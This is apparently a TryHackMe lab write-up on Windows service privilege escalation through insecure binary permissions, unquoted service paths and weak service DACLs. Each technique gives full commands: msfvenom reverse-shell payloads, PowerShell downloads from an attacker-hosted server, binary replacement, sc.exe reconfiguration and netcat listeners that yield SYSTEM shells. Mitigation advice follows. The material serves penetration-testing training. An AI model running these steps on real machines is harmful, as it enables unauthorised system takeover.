# Abusing Windows Service Misconfigurations — Insecure Permissions, Unquoted Paths & Weak DACLs

**Category:** Privilege Escalation (Windows) — Service Misconfiguration Abuse
**Platform:** TryHackMe

## Overview

Windows services run with their own configured privilege level — often `LocalSystem` — and are defined by a path, a set of permissions, and an access-control list, any of which can be misconfigured independently of the others. This write-up documents three distinct service-based privilege-escalation techniques: replacing an insecurely-permissioned service binary, exploiting an unquoted service path, and abusing an overly permissive service DACL — each ending in a SYSTEM/privileged reverse shell.

## Understanding Service Structure (Enumeration Basics)

**Query a service's configuration:**
```cmd
sc qc apphostsvc
```
All service configuration is also stored directly in the registry under:
```
HKLM\SYSTEM\CurrentControlSet\Services\
```

**Find services whose executable lives under `Program Files`:**
```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "C:\Program Files"
```

**Check permissions on a service's installation directory:**
```cmd
icacls "C:\Program Files\Amazon"
```

## Technique 1 — Insecure Permissions on the Service Executable

**Concept:** If the service's binary file (or its containing directory) is writable by an unprivileged user, that binary can simply be replaced outright — the Service Control Manager (SCM) will execute whatever file sits at the configured path, with the service's configured privilege level, regardless of who placed it there.

**Step 1 — Generate the payload and host it (attacker machine):**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4445 -f exe-service -o rev-svc.exe
python3 -m http.server 8000
```

**Step 2 — Download the payload (target, PowerShell):**
```powershell
(New-Object System.Net.WebClient).DownloadFile('http://<ATTACKER_IP>:8000/rev-svc.exe', 'rev-svc.exe')
```

**Step 3 — Back up and replace the original service binary (target, cmd):**
```cmd
cd C:\PROGRA~2\SYSTEM~1\
move WService.exe WService.exe.bkp
move C:\Users\thm-unpriv\rev-svc.exe WService.exe
icacls WService.exe /grant Everyone:F
```

**Step 4 — Start the listener (attacker machine):**
```bash
nc -lvp 4445
```

**Step 5 — Restart the service to trigger execution of the new binary (target, cmd):**
```cmd
sc.exe stop windowsscheduler
sc.exe start windowsscheduler
```
Because the SCM has no way to verify the binary's authenticity before launching it, restarting the service directly runs the attacker's payload with the service's configured privilege level.

## Technique 2 — Unquoted Service Path Privilege Escalation

**The Concept:** When a service's executable path contains spaces and is **not wrapped in quotes**, the Service Control Manager becomes ambiguous about where the actual executable name ends — since spaces normally also separate command-line arguments.

**How it works:** Given an unquoted path like:
```
C:\MyPrograms\Disk Sorter Enterprise\bin\disksrs.exe
```
The SCM attempts to resolve and execute candidates **incrementally**, in this exact order:
```
C:\MyPrograms\Disk.exe
C:\MyPrograms\Disk Sorter.exe
C:\MyPrograms\Disk Sorter Enterprise\bin\disksrs.exe
```

**The exploitation condition:** if an unprivileged user has **write access to any parent directory** along that path (e.g. `C:\MyPrograms`), they can plant a malicious executable matching one of the earlier-checked candidate names (`Disk.exe`) — and the SCM will run it **before ever reaching the legitimate binary**.

**Step 1 — Generate the payload (attacker machine):**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4446 -f exe-service -o rev-svc2.exe
python3 -m http.server 8000
```

**Step 2 — Download the payload (target, PowerShell):**
```powershell
(New-Object System.Net.WebClient).DownloadFile('http://<ATTACKER_IP>:8000/rev-svc2.exe', 'rev-svc2.exe')
```

**Step 3 — Place it at the first candidate path and grant execute permissions (target, cmd):**
```cmd
move C:\Users\thm-unpriv\rev-svc2.exe C:\MyPrograms\Disk.exe
icacls C:\MyPrograms\Disk.exe /grant Everyone:F
```

**Step 4 — Start the listener (attacker machine):**
```bash
nc -lvp 4446
```

**Step 5 — Restart the affected service (target, cmd):**
```cmd
sc.exe stop "disk sorter enterprise"
sc.exe start "disk sorter enterprise"
```

**Result:** the SCM executes `C:\MyPrograms\Disk.exe` instead of the legitimate service binary, granting a reverse shell running with the privileges of the service's configured account (e.g. `svcusr2`) — without ever needing write access to the real service binary itself.

## Technique 3 — Insecure Service DACL Privilege Escalation

**The Concept:** Even when a service's binary path is correctly quoted and its executable file is securely permissioned, the **service object's own DACL** (managed through the SCM, independent of filesystem permissions) might grant modification rights to regular users.

**Key privilege:** if a group such as `BUILTIN\Users` holds **`SERVICE_ALL_ACCESS`** on the service object, any unprivileged user can directly reconfigure the service's properties — including its binary path and the account it runs under — with no filesystem write access required at all.

**Step 1 — Generate the payload (attacker machine):**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4447 -f exe-service -o rev-svc3.exe
python3 -m http.server 8000
```

**Step 2 — Download the payload to a user-writable location (target, PowerShell):**
```powershell
(New-Object System.Net.WebClient).DownloadFile('http://<ATTACKER_IP>:8000/rev-svc3.exe', 'C:\Users\thm-unpriv\rev-svc3.exe')
```

**Step 3 — Grant execution permissions (target, cmd):**
```cmd
icacls C:\Users\thm-unpriv\rev-svc3.exe /grant Everyone:F
```

**Step 4 — Reconfigure the service directly via its DACL-granted permissions (target, cmd):**
```cmd
sc.exe config THMService binPath= "C:\Users\thm-unpriv\rev-svc3.exe" obj= LocalSystem
```
> **Note:** the space after each `=` is required syntax for `sc.exe config` — omitting it causes the command to silently fail or misparse.

**Step 5 — Start the listener (attacker machine):**
```bash
nc -lvp 4447
```

**Step 6 — Restart the service (target, cmd):**
```cmd
sc.exe stop THMService
sc.exe start THMService
```

**Result:** the service now runs the attacker's payload directly under the **`NT AUTHORITY\SYSTEM`** account, providing an immediate, fully-privileged reverse shell — and notably, this technique even lets the attacker explicitly set *which* privileged account the payload runs as (`obj= LocalSystem`), rather than being limited to whatever account the service originally used.

## Key Takeaways

- **Three entirely independent layers of a Windows service can each be the weak point**: the binary file's own filesystem permissions, the ambiguity of an unquoted executable path, and the service object's own DACL (access list) within the Service Control Manager — a secure configuration requires getting all three right, not just one.
- **The unquoted-path technique requires no write access to the service binary or its directory at all** — only to *some parent directory* along the path, which is a meaningfully lower bar and easy to overlook during a permissions audit that only checks the binary itself.
- **A permissive service DACL (`SERVICE_ALL_ACCESS` for `BUILTIN\Users`) is the most powerful of the three** because it requires no filesystem access whatsoever — reconfiguring the service directly via `sc.exe config` lets the attacker even choose which privileged account the payload executes as.
- **All three techniques converge on the identical final exploitation pattern**: plant/point to a malicious binary, then restart the service — meaning once a misconfiguration of any of these three types is found, the exploitation steps that follow are essentially routine.
- **`wmic service get ... | findstr` and `icacls` are the fast enumeration one-liners** that make discovering candidates for all three techniques efficient, rather than manually inspecting every installed service.

## Mitigation

- Restrict write permissions on all service executables and their containing directories to Administrators/SYSTEM only — never `Everyone` or `BUILTIN\Users`.
- **Always quote service binary paths containing spaces** (`"C:\MyPrograms\Disk Sorter Enterprise\bin\disksrs.exe"`) to eliminate SCM path-resolution ambiguity entirely.
- Audit service DACLs regularly (e.g. via `sc sdshow <service>` or the `accesschk` tool) and remove `SERVICE_ALL_ACCESS`/`SERVICE_CHANGE_CONFIG` rights from any non-administrative group.
- Run services under the least-privileged account actually required for their function — avoid defaulting to `LocalSystem` where a dedicated, lower-privileged service account would suffice.
- Monitor for unexpected service configuration changes (`sc.exe config` events) and unexpected service binary modifications as a detection signal.

## Tools Used

- `sc.exe` (`qc`, `config`, `stop`, `start`) — service enumeration and reconfiguration
- `wmic`, `icacls` — service path/permission enumeration and modification
- `msfvenom` — reverse-shell payload generation (`exe-service` format)
- `python3 -m http.server`, PowerShell `WebClient.DownloadFile` — payload transfer
- `nc` (Netcat) — reverse shell catcher

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
